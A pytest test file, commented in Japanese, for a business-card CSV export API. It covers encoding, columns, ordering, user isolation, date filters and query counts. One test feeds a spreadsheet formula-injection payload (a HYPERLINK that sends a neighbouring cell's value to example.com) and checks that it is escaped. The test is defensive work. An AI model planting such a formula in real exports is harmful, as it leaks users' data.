"""名刺の CSV エクスポート（GET /exports/cards.csv）のテスト。

仕様書 docs/specs/exports.md（EXP-01〜EXP-20、テスト T-01〜T-15）に対応する。
Issue #35 の完了条件:
    - 自分の名刺と、最後に会った日・最新の会話の要約を CSV で取得できる
    - Excel で開いても文字化けしない（UTF-8 の BOM 付き）
    - 他のユーザーのデータは含まれない

CSV は、本物の利用者と同じく csv モジュールで読み直して確かめる。
文字列の部分一致で確かめると、クォートや改行の扱いが壊れていても通ってしまうため。
"""

import csv
import io
from collections.abc import Iterator
from contextlib import contextmanager
from datetime import datetime, timedelta, timezone
from typing import Any

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import event
from sqlalchemy.engine import Engine

from app.core.card_export import safe_cell
from tests.auth_helpers import LoggedInUser, log_in_new_user

URL = "/exports/cards.csv"

HEADER = [
    "ID",
    "氏名",
    "よみ",
    "会社名",
    "部署",
    "役職",
    "電話番号",
    "メールアドレス",
    "業界",
    "タグ",
    "最後に会った日時",
    "最新の会話の要約",
    "登録日時",
]

JST = timezone(timedelta(hours=9))


def _create_card(client: TestClient, name: str, **fields: Any) -> int:
    response = client.post("/cards", json={"name": name, **fields})
    assert response.status_code == 201, response.text
    card_id: int = response.json()["id"]
    return card_id


def _add_conversation(client: TestClient, card_id: int, met_at: str, **fields: Any) -> None:
    response = client.post(f"/cards/{card_id}/conversations", json={"met_at": met_at, **fields})
    assert response.status_code == 201, response.text


def _export_rows(client: TestClient, **params: str) -> list[dict[str, str]]:
    """CSV を取得し、見出しをキーにした辞書の並びにする。params はクエリパラメータ。"""
    response = client.get(URL, params=params)
    assert response.status_code == 200, response.text
    reader = csv.DictReader(io.StringIO(response.content.decode("utf-8-sig"), newline=""))
    return list(reader)


@contextmanager
def count_selects() -> Iterator[list[str]]:
    """この中で実行された SELECT 文を集める（tests/test_card_detail.py と同じ仕組み）。"""
    statements: list[str] = []

    def before_cursor_execute(
        conn: Any,
        cursor: Any,
        statement: str,
        parameters: Any,
        context: Any,
        executemany: bool,
    ) -> None:
        if statement.lstrip().upper().startswith("SELECT"):
            statements.append(statement)

    event.listen(Engine, "before_cursor_execute", before_cursor_execute)
    try:
        yield statements
    finally:
        event.remove(Engine, "before_cursor_execute", before_cursor_execute)


# ================================================================ 応答の形（T-01〜T-03）


def test_export_returns_csv_attachment(auth_client: TestClient) -> None:
    """T-01: 200 で、CSV として保存させるヘッダーが付くこと（EXP-03〜EXP-05）。"""
    _create_card(auth_client, "山田太郎")

    response = auth_client.get(URL)

    assert response.status_code == 200
    assert response.headers["content-type"] == "text/csv; charset=utf-8"
    assert response.headers["content-disposition"] == 'attachment; filename="cards.csv"'
    # 個人情報のまとまりなので、ブラウザやプロキシに保存させない
    assert response.headers["cache-control"] == "no-store"


def test_export_starts_with_bom(auth_client: TestClient) -> None:
    """T-02: 本文が BOM で始まり、日本語が UTF-8 で読めること（EXP-08）。

    BOM が無いと、日本語版の Excel は Shift_JIS だと思って読み、文字化けする。
    """
    _create_card(auth_client, "山田太郎", company="株式会社サンプル")

    body = auth_client.get(URL).content

    assert body.startswith(b"\xef\xbb\xbf")
    assert "株式会社サンプル" in body[3:].decode("utf-8")


def test_export_header_and_line_endings(auth_client: TestClient) -> None:
    """T-03: 1 行目の見出しが決まった順に並び、改行が CRLF であること（EXP-09, EXP-10）。"""
    _create_card(auth_client, "山田太郎")

    text = auth_client.get(URL).content.decode("utf-8-sig")

    first_line, _, rest = text.partition("\r\n")
    assert first_line.split(",") == HEADER
    assert rest.endswith("\r\n")
    # CRLF 以外の改行（LF だけ）が混ざっていない
    assert "\n" not in text.replace("\r\n", "")


# ================================================================ 各列の中身（T-04〜T-08）


def test_export_card_fields(auth_client: TestClient) -> None:
    """T-04: 名刺の各項目が列に入り、未入力の項目は空の欄になること（EXP-10, EXP-11）。"""
    filled = _create_card(
        auth_client,
        "山田太郎",
        name_kana="やまだたろう",
        company="株式会社サンプル",
        department="開発部",
        job_title="部長",
        phone="03-1234-5678",
        email="yamada@example.com",
        industry="製造業",
    )
    empty = _create_card(auth_client, "佐藤花子")

    by_id = {row["ID"]: row for row in _export_rows(auth_client)}

    # 登録日時は DB の時計で決まるので、ここでは比べない（T-05 で確かめる）
    assert {k: v for k, v in by_id[str(filled)].items() if k != "登録日時"} == {
        "ID": str(filled),
        "氏名": "山田太郎",
        "よみ": "やまだたろう",
        "会社名": "株式会社サンプル",
        "部署": "開発部",
        "役職": "部長",
        "電話番号": "03-1234-5678",
        "メールアドレス": "yamada@example.com",
        "業界": "製造業",
        "タグ": "",
        "最後に会った日時": "",
        "最新の会話の要約": "",
    }
    # NULL は "None" や "null" ではなく空の欄になる
    for column in ["よみ", "会社名", "部署", "役職", "電話番号", "メールアドレス", "業界"]:
        assert by_id[str(empty)][column] == ""


def test_export_created_at_in_jst(auth_client: TestClient) -> None:
    """T-05（登録日時）: 日本時間の YYYY-MM-DD HH:MM になること（EXP-14）。

    期待値は API（JSON）が返す created_at を日本時間に直して作る。
    """
    card_id = _create_card(auth_client, "山田太郎")
    created_at = datetime.fromisoformat(auth_client.get(f"/cards/{card_id}").json()["created_at"])

    [row] = _export_rows(auth_client)

    assert row["登録日時"] == created_at.astimezone(JST).strftime("%Y-%m-%d %H:%M")


def test_export_last_met_at(auth_client: TestClient) -> None:
    """T-05: 最後に会った日時が met_at の最大値で、日本時間で書かれること（EXP-10, EXP-14）。

    UTC で 2026-12-15 01:30 は日本時間の 10:30。秒は切り捨てる。
    会話記録の無い名刺は空。
    """
    met = _create_card(auth_client, "山田太郎")
    _add_conversation(auth_client, met, "2026-12-08T10:00:00+09:00")
    _add_conversation(auth_client, met, "2026-12-15T01:30:45Z")  # これが最大
    _add_conversation(auth_client, met, "2026-12-01T10:00:00+09:00")
    never = _create_card(auth_client, "佐藤花子")

    by_id = {row["ID"]: row for row in _export_rows(auth_client)}

    assert by_id[str(met)]["最後に会った日時"] == "2026-12-15 10:30"
    assert by_id[str(never)]["最後に会った日時"] == ""


def test_export_summary_is_from_latest_conversation(auth_client: TestClient) -> None:
    """T-06: 要約が最新の会話記録のものであること（EXP-13）。

    登録した順ではなく met_at の順で決まる。最後に登録した過去の会話の要約は出ない。
    """
    card_id = _create_card(auth_client, "山田太郎")
    _add_conversation(auth_client, card_id, "2026-12-08T10:00:00+09:00", summary="2 回目")
    _add_conversation(auth_client, card_id, "2026-12-15T10:00:00+09:00", summary="最新")
    _add_conversation(auth_client, card_id, "2026-12-01T10:00:00+09:00", summary="後から入力")

    [row] = _export_rows(auth_client)

    assert row["最新の会話の要約"] == "最新"


def test_export_summary_tie_breaks_by_id(auth_client: TestClient) -> None:
    """T-06: 会った日時が同じなら、id の大きい（後から登録した）会話記録の要約になること。"""
    card_id = _create_card(auth_client, "山田太郎")
    _add_conversation(auth_client, card_id, "2026-12-15T10:00:00+09:00", summary="先に登録")
    _add_conversation(auth_client, card_id, "2026-12-15T10:00:00+09:00", summary="後に登録")

    [row] = _export_rows(auth_client)

    assert row["最新の会話の要約"] == "後に登録"


def test_export_summary_empty_when_latest_has_none(auth_client: TestClient) -> None:
    """T-07: 最新の会話記録に要約が無ければ、古い要約があっても空になること（EXP-13）。

    古い会話の要約で埋めると、「最新の会話の要約」の下に古い内容が出て取り違える。
    """
    card_id = _create_card(auth_client, "山田太郎")
    _add_conversation(auth_client, card_id, "2026-12-01T10:00:00+09:00", summary="古い要約")
    _add_conversation(auth_client, card_id, "2026-12-15T10:00:00+09:00")

    [row] = _export_rows(auth_client)

    assert row["最新の会話の要約"] == ""
    assert row["最後に会った日時"] == "2026-12-15 10:00"


def test_export_quotes_commas_quotes_and_newlines(auth_client: TestClient) -> None:
    """T-08: カンマ・ダブルクォート・改行を含む値が、読み直すと元に戻ること（EXP-09）。"""
    summary = '予算は来期、まずは "小さく" 始めたい。\n担当: 佐藤, 鈴木\r\n次回は 1 月'
    card_id = _create_card(auth_client, "山田, 太郎")
    _add_conversation(auth_client, card_id, "2026-12-15T10:00:00+09:00", summary=summary)

    [row] = _export_rows(auth_client)

    assert row["氏名"] == "山田, 太郎"
    assert row["最新の会話の要約"] == summary


# ================================================================ 数式の打ち消し（T-09）


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        ("=1+1", "'=1+1"),
        ("+81312345678", "'+81312345678"),
        ("-予算の確認", "'-予算の確認"),
        ("@SUM(A1)", "'@SUM(A1)"),
        ("\t=1+1", "'\t=1+1"),
        ("\r=1+1", "'\r=1+1"),
        # 当てはまらないものは変えない（EXP-18）
        ("山田太郎", "山田太郎"),
        ("03-1234-5678", "03-1234-5678"),
        ("a=b", "a=b"),
        (" =1+1", " =1+1"),
        ("", ""),
    ],
)
def test_safe_cell(value: str, expected: str) -> None:
    """T-09: 数式として動く記号で始まる値だけに ' が付くこと（EXP-16, EXP-18）。"""
    assert safe_cell(value) == expected


def test_export_escapes_formulas_in_every_column(auth_client: TestClient) -> None:
    """T-09: 数式の打ち消しが、名刺の項目にも要約にも効くこと（EXP-17）。

    Excel は =HYPERLINK(...) のようなセルをリンクとして表示し、クリックで
    隣のセルの値を外部に送れてしまう。名刺の値は OCR や利用者の入力なので信用しない。
    """
    card_id = _create_card(
        auth_client,
        '=HYPERLINK("https://example.com/?q="&B2,"詳細")',
        company="@会社",
        phone="+81312345678",
    )
    _add_conversation(auth_client, card_id, "2026-12-15T10:00:00+09:00", summary="- 予算の確認")

    [row] = _export_rows(auth_client)

    assert row["氏名"] == '\'=HYPERLINK("https://example.com/?q="&B2,"詳細")'
    assert row["会社名"] == "'@会社"
    assert row["電話番号"] == "'+81312345678"
    assert row["最新の会話の要約"] == "'- 予算の確認"


# ================================================================ 並び順・持ち主（T-10〜T-13）


def test_export_order_matches_card_list(auth_client: TestClient) -> None:
    """T-10: 行の並び順が一覧（GET /cards）と同じであること（EXP-15）。

    最後に会った日時の降順で、会話記録の無い名刺は後ろに、登録の新しい順。
    登録順とは違う並びになるデータで確かめる。
    """
    old_meeting = _create_card(auth_client, "1 か月前に会った人")
    never_a = _create_card(auth_client, "会っていない人 A")
    recent_meeting = _create_card(auth_client, "昨日会った人")
    never_b = _create_card(auth_client, "会っていない人 B")
    _add_conversation(auth_client, old_meeting, "2026-11-10T10:00:00+09:00")
    _add_conversation(auth_client, recent_meeting, "2026-12-14T10:00:00+09:00")

    exported = [int(row["ID"]) for row in _export_rows(auth_client)]
    listed = [card["id"] for card in auth_client.get("/cards").json()]

    assert exported == listed
    assert exported[:2] == [recent_meeting, old_meeting]
    assert set(exported[2:]) == {never_a, never_b}


def test_export_excludes_other_users(client: TestClient, auth_client: TestClient) -> None:
    """T-11: 他のユーザーの名刺と、その会話記録の要約が含まれないこと（EXP-02）。"""
    other: LoggedInUser = log_in_new_user(client, "other@example.com")
    mine = _create_card(auth_client, "自分の名刺")
    response = client.post("/cards", json={"name": "他人の名刺"}, headers=other.headers)
    assert response.status_code == 201, response.text
    others_card = response.json()["id"]
    response = client.post(
        f"/cards/{others_card}/conversations",
        json={"met_at": "2026-12-15T10:00:00+09:00", "summary": "他人の要約"},
        headers=other.headers,
    )
    assert response.status_code == 201, response.text

    rows = _export_rows(auth_client)

    assert [row["ID"] for row in rows] == [str(mine)]
    text = auth_client.get(URL).content.decode("utf-8-sig")
    assert "他人の名刺" not in text
    assert "他人の要約" not in text


def test_export_without_cards_has_only_header(auth_client: TestClient) -> None:
    """T-12: 名刺が 0 枚なら、200 で見出しの行だけを返すこと（EXP-03）。"""
    response = auth_client.get(URL)

    assert response.status_code == 200
    assert response.content.decode("utf-8-sig") == ",".join(HEADER) + "\r\n"


@pytest.mark.parametrize("authorization", [None, "Bearer invalid-token"])
def test_export_requires_login(client: TestClient, authorization: str | None) -> None:
    """T-13: 未ログイン・不正なトークンは 401 になること（EXP-01）。"""
    headers = {} if authorization is None else {"Authorization": authorization}

    response = client.get(URL, headers=headers)

    assert response.status_code == 401


# ================================================================ 性能（T-14）


def _export_selects(client: TestClient, **params: str) -> list[str]:
    with count_selects() as statements:
        response = client.get(URL, params=params)
    assert response.status_code == 200, response.text
    return statements


def test_export_select_count_does_not_grow(auth_client: TestClient) -> None:
    """T-14: 名刺が 1 枚でも 5 枚でも SELECT の数が変わらず、transcript を読まないこと。

    名刺ごとに会話記録を読みにいく書き方（N+1）だと、枚数ぶん SELECT が増える。
    transcript は数万文字になりうるので、要約しか使わない書き出しでは読まない（EXP-20）。
    """
    first = _create_card(auth_client, "1 枚目")
    _add_conversation(auth_client, first, "2026-12-15T10:00:00+09:00", transcript="全文")
    one = _export_selects(auth_client)

    for i in range(4):
        card_id = _create_card(auth_client, f"{i + 2} 枚目")
        _add_conversation(auth_client, card_id, "2026-12-15T10:00:00+09:00", summary="要約")
    five = _export_selects(auth_client)

    assert len(five) == len(one)
    assert all("transcript" not in statement for statement in five)


# ================================================================ OpenAPI（T-15）


def test_export_is_in_openapi(auth_client: TestClient) -> None:
    """T-15: /openapi.json に載り、応答が text/csv であること（EXP-07）。

    フロントの型生成や /docs から、JSON ではなく CSV が返ると分かるようにする。
    """
    schema = auth_client.get("/openapi.json").json()

    operation = schema["paths"][URL]["get"]
    assert "text/csv" in operation["responses"]["200"]["content"]
    assert "application/json" not in operation["responses"]["200"]["content"]
    # 会った期間（§2.1）。フロントの型生成で、日付の任意のパラメータになる
    parameters = {parameter["name"]: parameter for parameter in operation["parameters"]}
    for name in ["from", "to"]:
        assert parameters[name]["in"] == "query"
        assert parameters[name]["required"] is False
        assert {"type": "string", "format": "date"} in parameters[name]["schema"]["anyOf"]


# ================================================================ 会った期間（T-16〜T-22）


def _ids(rows: list[dict[str, str]]) -> list[int]:
    return [int(row["ID"]) for row in rows]


def test_period_returns_only_cards_met_in_period(auth_client: TestClient) -> None:
    """T-16: 期間の中に会話記録がある名刺だけが返ること（EXP-23）。

    会話記録の無い名刺と、期間の外でだけ会った名刺は返らない。
    """
    inside = _create_card(auth_client, "12 月に会った人")
    outside = _create_card(auth_client, "11 月にだけ会った人")
    _create_card(auth_client, "会っていない人")
    _add_conversation(auth_client, inside, "2026-12-10T10:00:00+09:00")
    _add_conversation(auth_client, outside, "2026-11-10T10:00:00+09:00")

    rows = _export_rows(auth_client, **{"from": "2026-12-01", "to": "2026-12-31"})

    assert _ids(rows) == [inside]


@pytest.mark.parametrize(
    ("met_at", "included"),
    [
        # 日本時間で 12/1 になった瞬間。UTC ではまだ 11/30 の 15:00
        ("2026-11-30T15:00:00Z", True),
        ("2026-12-01T00:00:00+09:00", True),
        # 日本時間で 11/30 の最後。UTC で見ると 11/30 の 14:59 で、どちらでも期間の外
        ("2026-11-30T23:59:59+09:00", False),
        # to の日（12/31）の最後まで含む
        ("2026-12-31T23:59:59+09:00", True),
        # 日本時間で 1/1 になったら外。UTC ではまだ 12/31 の 15:00
        ("2026-12-31T15:00:00Z", False),
        ("2027-01-01T00:00:00+09:00", False),
    ],
)
def test_period_boundaries_are_inclusive_in_jst(
    auth_client: TestClient, met_at: str, included: bool
) -> None:
    """T-17: 期間の両端の日を含み、日本時間の日付で判定すること（EXP-21）。

    UTC の日付で判定すると、日本時間の朝 0〜9 時に会った記録が前日扱いになる。
    """
    card_id = _create_card(auth_client, "山田太郎")
    _add_conversation(auth_client, card_id, met_at)

    rows = _export_rows(auth_client, **{"from": "2026-12-01", "to": "2026-12-31"})

    assert _ids(rows) == ([card_id] if included else [])


def test_period_uses_only_conversations_in_period(auth_client: TestClient) -> None:
    """T-18: 最後に会った日時と要約が、期間の中の会話記録から求まること（EXP-24）。

    12 月を指定したのに、1 月に会ったときの要約が出ると、期間を指定した意味がなくなる。
    """
    card_id = _create_card(auth_client, "山田太郎")
    _add_conversation(auth_client, card_id, "2026-11-20T10:00:00+09:00", summary="11 月の要約")
    _add_conversation(auth_client, card_id, "2026-12-01T10:00:00+09:00", summary="12 月初めの要約")
    _add_conversation(auth_client, card_id, "2026-12-20T10:00:00+09:00", summary="12 月の要約")
    _add_conversation(auth_client, card_id, "2027-01-10T10:00:00+09:00", summary="1 月の要約")

    [row] = _export_rows(auth_client, **{"from": "2026-12-01", "to": "2026-12-31"})

    assert row["最後に会った日時"] == "2026-12-20 10:00"
    assert row["最新の会話の要約"] == "12 月の要約"


def test_period_with_only_from_or_to(auth_client: TestClient) -> None:
    """T-19: from だけ・to だけでも絞り込めること（EXP-22）。

    指定しなかった側には制限を付けない。どちらを指定しても、会話記録の無い名刺は返らない。
    """
    november = _create_card(auth_client, "11 月に会った人")
    january = _create_card(auth_client, "1 月に会った人")
    _create_card(auth_client, "会っていない人")
    _add_conversation(auth_client, november, "2026-11-10T10:00:00+09:00")
    _add_conversation(auth_client, january, "2027-01-10T10:00:00+09:00")

    assert _ids(_export_rows(auth_client, **{"from": "2026-12-01"})) == [january]
    assert _ids(_export_rows(auth_client, to="2026-12-31")) == [november]


def test_period_from_after_to_is_rejected(auth_client: TestClient) -> None:
    """T-20: from が to より後なら 422、同じ日ならその 1 日になること（EXP-25）。"""
    card_id = _create_card(auth_client, "山田太郎")
    _add_conversation(auth_client, card_id, "2026-12-15T10:00:00+09:00")

    rejected = auth_client.get(URL, params={"from": "2026-12-16", "to": "2026-12-15"})
    one_day = _export_rows(auth_client, **{"from": "2026-12-15", "to": "2026-12-15"})

    assert rejected.status_code == 422
    assert rejected.json() == {"detail": "from は to 以前の日付にしてください"}
    assert _ids(one_day) == [card_id]


@pytest.mark.parametrize(
    "params",
    [
        {"from": "2026-13-01"},
        {"from": "2026/12/01"},
        {"to": "12月1日"},
        {"to": "2026-12-01T10:00:00+09:00"},
    ],
)
def test_period_with_invalid_date_is_rejected(
    auth_client: TestClient, params: dict[str, str]
) -> None:
    """T-21: 日付の形式が正しくなければ 422 になること（EXP-26）。"""
    response = auth_client.get(URL, params=params)

    assert response.status_code == 422


def test_period_select_count_does_not_grow(auth_client: TestClient) -> None:
    """T-22: 期間を指定しても、名刺の枚数によらず SELECT の数が変わらないこと（EXP-19）。"""
    period = {"from": "2026-12-01", "to": "2026-12-31"}
    first = _create_card(auth_client, "1 枚目")
    _add_conversation(auth_client, first, "2026-12-15T10:00:00+09:00")
    one = _export_selects(auth_client, **period)

    for i in range(4):
        card_id = _create_card(auth_client, f"{i + 2} 枚目")
        _add_conversation(auth_client, card_id, "2026-12-15T10:00:00+09:00", summary="要約")
    five = _export_selects(auth_client, **period)

    assert len(five) == len(one)
    assert len(_export_rows(auth_client, **period)) == 5


# ======================================================= タグ（docs/specs/tags.md T-21・T-22）


def _attach_tag(client: TestClient, card_id: int, name: str) -> None:
    response = client.post(f"/cards/{card_id}/tags", json={"name": name})
    assert response.status_code == 201, response.text


def test_export_tags_column(auth_client: TestClient) -> None:
    """T-21: タグの列が業界の次にあり、名前の順に 、 でつながること（TAG-28, TAG-29）。

    タグが無ければ空の欄。並びは文字コード順（大文字が小文字より先）。
    """
    tagged = _create_card(auth_client, "山田太郎", industry="製造業")
    untagged = _create_card(auth_client, "佐藤花子")
    for name in ["見込み顧客", "b-tag", "展示会A", "B-tag"]:
        _attach_tag(auth_client, tagged, name)

    by_id = {row["ID"]: row for row in _export_rows(auth_client)}

    assert HEADER.index("タグ") == HEADER.index("業界") + 1
    assert by_id[str(tagged)]["タグ"] == "、".join(
        sorted(["見込み顧客", "b-tag", "展示会A", "B-tag"])
    )
    assert by_id[str(untagged)]["タグ"] == ""


def test_export_tags_column_escapes_formulas(auth_client: TestClient) -> None:
    """T-21: つないだ後のタグの値にも、数式の打ち消しがかかること（TAG-30）。"""
    card_id = _create_card(auth_client, "山田太郎")
    _attach_tag(auth_client, card_id, "=1+1")

    [row] = _export_rows(auth_client)

    assert row["タグ"] == "'=1+1"


def test_export_tags_select_count_does_not_grow(auth_client: TestClient) -> None:
    """T-22: タグを付けた名刺が 1 枚でも 5 枚でも、SELECT の数が変わらないこと（TAG-31）。"""
    first = _create_card(auth_client, "1 枚目")
    _attach_tag(auth_client, first, "展示会A")
    one = _export_selects(auth_client)

    for i in range(4):
        card_id = _create_card(auth_client, f"{i + 2} 枚目")
        _attach_tag(auth_client, card_id, f"タグ{i}")
    five = _export_selects(auth_client)

    assert len(five) == len(one)


def test_period_to_last_possible_date(auth_client: TestClient) -> None:
    """to=9999-12-31（date の最大）でも 500 にならず、上限なしと同じになること（EXP-21）。"""
    card_id = _create_card(auth_client, "会った人")
    _add_conversation(auth_client, card_id, "2026-12-15T10:00:00+09:00")

    assert _ids(_export_rows(auth_client, to="9999-12-31")) == [card_id]
